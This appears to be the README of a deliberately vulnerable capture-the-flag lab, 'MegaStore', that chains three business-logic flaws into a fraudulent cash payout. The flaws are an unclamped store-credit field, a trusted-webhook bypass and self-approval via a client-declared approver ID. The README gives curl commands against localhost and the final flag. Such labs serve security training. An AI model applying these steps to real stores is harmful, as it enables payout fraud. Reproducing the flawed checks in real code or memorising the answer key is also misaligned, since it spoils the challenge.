# MegaStore — Boss App

**Category:** 08-business-logic
**Stack:** Node.js / Express
**Port:** 16000

---

## Scenario

MegaStore lets a customer check out, request a cash payout of their
store credit, and have that payout approved. Three business logic
flaws from this category chain together into a fraudulent cash-out:

```
Stage 1 (Price/Quantity Manipulation) → manufacture a huge store credit
Stage 2 (Workflow Bypass, trusted      → fake "finance confirmed" on the
         webhook pattern)                payout request
Stage 3 (Self-Approval Flaw)           → approve your own payout anyway
```

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 16000
```

## Attack Chain

### Stage 1 — Manufacture a store credit

```bash
curl -s -X POST http://localhost:16000/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:16000/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X POST http://localhost:16000/api/checkout \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"item":"widget","quantity":1,"storeCredit":10000}'
```

### Stage 2 — Request a payout, then fake finance confirmation

```bash
PID=$(curl -s -X POST http://localhost:16000/api/payout/request \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"amount":9500.01}' | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:16000/api/payout/$PID/finance-confirm \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"confirmed":true}'
```

### Stage 3 — Approve your own payout

```bash
curl -s -X POST http://localhost:16000/api/payout/$PID/approve \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"approverId":9999}'
```

**FINAL FLAG:** `MSB{price_manipulation_workflow_bypass_self_approval_cashout_chain}`

---

## Progress Check

```bash
curl -s http://localhost:16000/api/chain-status
```

## Chain Summary

```
[Stage 1]  Price/Quantity Manipulation — an unclamped storeCredit field
           drives checkout negative, crediting the attacker's own account
    ↓
[Stage 2]  Workflow Bypass — an endpoint meant for a trusted internal
           finance webhook just believes whatever `confirmed` flag the
           caller sends
    ↓
[Stage 3]  Self-Approval Flaw — the final approval check compares the
           requester against a client-DECLARED approver identity, not
           the real authenticated session
```

None of these three bugs involves breaking authentication or reading
anyone else's data — every step is the application doing exactly what
it was told, by fields nobody thought to double-check.
